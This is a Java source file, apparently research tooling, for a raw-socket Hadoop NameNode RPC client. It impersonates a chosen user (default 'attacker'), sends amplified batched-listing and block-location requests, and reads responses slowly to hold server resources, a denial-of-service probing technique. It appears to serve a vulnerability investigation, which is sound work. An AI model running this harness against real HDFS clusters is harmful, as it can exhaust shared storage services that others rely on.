import java.io.*;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.security.SecureRandom;
import java.util.*;
import org.apache.hadoop.thirdparty.protobuf.ByteString;
import org.apache.hadoop.thirdparty.protobuf.Message;
import org.apache.hadoop.ipc.protobuf.RpcHeaderProtos.*;
import org.apache.hadoop.ipc.protobuf.IpcConnectionContextProtos.*;
import org.apache.hadoop.ipc.protobuf.ProtobufRpcEngine2Protos.RequestHeaderProto;
import org.apache.hadoop.hdfs.protocol.proto.ClientNamenodeProtocolProtos.*;

/**
 * S1 amendment A4 (post-verdict holder diagnostic). Command-driven NameNode client on plain sockets (framing as
 * BatchFlood). It polls <cmd-dir>/cmd-<n> (n = 0, 1, ...), executes the one-line command, prints one JSON line and
 * writes <cmd-dir>/done-<n>. Every call is answered and its whole response read before the command is done.
 *   open <id>                     new connection <id> (handshake only)
 *   batch <id> <m> <path> [d]     getBatchedListing{paths = <path> x m, needLocation = true}
 *   gbl <id> <path> [d]           getBlockLocations(<path>, 0, Long.MAX_VALUE)
 *   small <id> <path> [d]         getFileInfo(<path>) (a small response)
 *   [d] = ms the client waits after sending before it starts reading (a slow reader; default 0);
 *   [p<ms>] = the client reads the 4-byte length prefix at once (i.e. waits until the server starts writing), then
 *             pauses <ms> before reading the rest (a slow reader that does not depend on the server's build time)
 *   close <id>                    close the socket of connection <id>
 *   exit
 * Usage: HolderClient --host H --port 8020 --cmd-dir D [--user attacker]
 */
public class HolderClient {
  static final String proto = "org.apache.hadoop.hdfs.protocol.ClientProtocol";
  static String host, user; static int port;
  static final class C { Socket s; OutputStream os; DataInputStream in; ByteString cid; int callId; }
  static final Map<Integer, C> conns = new HashMap<>();

  static void log(String ev, String kv) {
    System.out.println("{\"t\":" + System.currentTimeMillis() + ",\"ev\":\"" + ev + "\"" + (kv.isEmpty() ? "" : "," + kv) + "}");
    System.out.flush();
  }
  static byte[] frame(Message... msgs) throws IOException {
    ByteArrayOutputStream b = new ByteArrayOutputStream();
    for (Message m : msgs) m.writeDelimitedTo(b);
    byte[] body = b.toByteArray();
    ByteArrayOutputStream f = new ByteArrayOutputStream();
    new DataOutputStream(f).writeInt(body.length);
    f.write(body);
    return f.toByteArray();
  }
  static String esc(Object o) {
    String s = String.valueOf(o).replace('"', '\'').replace('\n', ' ').replace('\\', '/');
    return s.length() > 200 ? s.substring(0, 200) : s;
  }

  static C open(int id) throws IOException {
    C c = new C();
    byte[] cid = new byte[16]; new SecureRandom().nextBytes(cid);
    c.cid = ByteString.copyFrom(cid);
    c.s = new Socket();
    c.s.connect(new InetSocketAddress(host, port), 10000);
    c.os = new BufferedOutputStream(c.s.getOutputStream(), 65536);
    c.in = new DataInputStream(new BufferedInputStream(c.s.getInputStream(), 1 << 20));
    c.os.write(new byte[] {'h', 'r', 'p', 'c', 9, 0, 0});
    c.os.write(frame(RpcRequestHeaderProto.newBuilder().setRpcKind(RpcKindProto.RPC_PROTOCOL_BUFFER)
            .setRpcOp(RpcRequestHeaderProto.OperationProto.RPC_FINAL_PACKET).setCallId(-3).setClientId(c.cid)
            .setRetryCount(-1).build(),
        IpcConnectionContextProto.newBuilder().setProtocol(proto)
            .setUserInfo(UserInformationProto.newBuilder().setEffectiveUser(user)).build()));
    c.os.flush();
    conns.put(id, c);
    return c;
  }

  static String call(int id, String method, Message req, long delayMs) throws Exception {
    C c = conns.get(id);
    if (c == null) throw new IOException("no connection " + id);
    RequestHeaderProto rh = RequestHeaderProto.newBuilder().setMethodName(method)
        .setDeclaringClassProtocolName(proto).setClientProtocolVersion(1).build();
    int callId = c.callId++;
    long t0 = System.currentTimeMillis();
    c.os.write(frame(RpcRequestHeaderProto.newBuilder().setRpcKind(RpcKindProto.RPC_PROTOCOL_BUFFER)
        .setRpcOp(RpcRequestHeaderProto.OperationProto.RPC_FINAL_PACKET).setCallId(callId).setClientId(c.cid)
        .setRetryCount(-1).build(), rh, req));
    c.os.flush();
    if (delayMs > 0) Thread.sleep(delayMs);   // a slow reader: the server's write fills the socket buffers first
    long len = c.in.readInt() & 0xffffffffL;
    if (delayMs < 0) Thread.sleep(-delayMs);  // "p<ms>": pause once the server has started writing (after the length prefix)
    long t1 = System.currentTimeMillis();
    byte[] all = null; byte[] buf = new byte[1 << 20];
    // read the header from the first chunk, drain the rest
    int first = (int) Math.min(len, 4096);
    byte[] head = new byte[first];
    c.in.readFully(head);
    long left = len - first;
    while (left > 0) { int r = c.in.read(buf, 0, (int) Math.min(buf.length, left)); if (r < 0) throw new EOFException("left " + left); left -= r; }
    RpcResponseHeaderProto h = RpcResponseHeaderProto.parseDelimitedFrom(new ByteArrayInputStream(head));
    long t2 = System.currentTimeMillis();
    String extra = "";
    if (h.getStatus() != RpcResponseHeaderProto.RpcStatusProto.SUCCESS)
      extra = ",\"exc\":\"" + esc(h.getExceptionClassName()) + "\",\"msg\":\"" + esc(h.getErrorMsg()) + "\"";
    return "\"conn\":" + id + ",\"lport\":" + c.s.getLocalPort() + ",\"method\":\"" + method + "\",\"callId\":" + callId
        + ",\"first_byte_ms\":" + (t1 - t0) + ",\"ms\":" + (t2 - t0) + ",\"len\":" + (len + 4) + ",\"status\":\"" + h.getStatus() + "\"" + extra;
  }

  static long dl(String[] w, int i) {
    if (w.length <= i) return 0;
    return w[i].startsWith("p") ? -Long.parseLong(w[i].substring(1)) : Long.parseLong(w[i]);
  }

  public static void main(String[] a) throws Exception {
    Map<String, String> o = new HashMap<>();
    for (int i = 0; i < a.length; i++) o.put(a[i].substring(2), a[++i]);
    host = o.get("host"); port = Integer.parseInt(o.getOrDefault("port", "8020")); user = o.getOrDefault("user", "attacker");
    File dir = new File(o.get("cmd-dir"));
    log("start", "\"host\":\"" + host + "\",\"user\":\"" + user + "\"");
    for (int n = 0; ; n++) {
      File cf = new File(dir, "cmd-" + n);
      while (!cf.exists()) Thread.sleep(50);
      Thread.sleep(20);
      String line = new String(java.nio.file.Files.readAllBytes(cf.toPath())).trim();
      String[] w = line.split("\\s+");
      String res;
      try {
        switch (w[0]) {
          case "open": { C c = open(Integer.parseInt(w[1])); res = "\"conn\":" + w[1] + ",\"lport\":" + c.s.getLocalPort(); break; }
          case "batch": {
            int m = Integer.parseInt(w[2]);
            List<String> paths = new ArrayList<>(m); for (int i = 0; i < m; i++) paths.add(w[3]);
            res = call(Integer.parseInt(w[1]), "getBatchedListing", GetBatchedListingRequestProto.newBuilder().addAllPaths(paths)
                .setStartAfter(ByteString.EMPTY).setNeedLocation(true).build(), dl(w, 4)) + ",\"m\":" + m;
            break; }
          case "gbl":
            res = call(Integer.parseInt(w[1]), "getBlockLocations", GetBlockLocationsRequestProto.newBuilder().setSrc(w[2])
                .setOffset(0).setLength(Long.MAX_VALUE).build(), dl(w, 3));
            break;
          case "small":
            res = call(Integer.parseInt(w[1]), "getFileInfo", GetFileInfoRequestProto.newBuilder().setSrc(w[2]).build(), dl(w, 3));
            break;
          case "close": { C c = conns.remove(Integer.parseInt(w[1])); if (c != null) c.s.close(); res = "\"conn\":" + w[1]; break; }
          case "exit": log("exit", ""); new File(dir, "done-" + n).createNewFile(); System.exit(0); return;
          default: res = "\"unknown\":\"" + esc(line) + "\"";
        }
      } catch (Throwable e) {
        res = "\"error\":\"" + esc(e.getClass().getName() + ": " + e.getMessage()) + "\"";
      }
      log("cmd", "\"n\":" + n + ",\"cmd\":\"" + esc(line) + "\"," + res);
      new File(dir, "done-" + n).createNewFile();
    }
  }
}
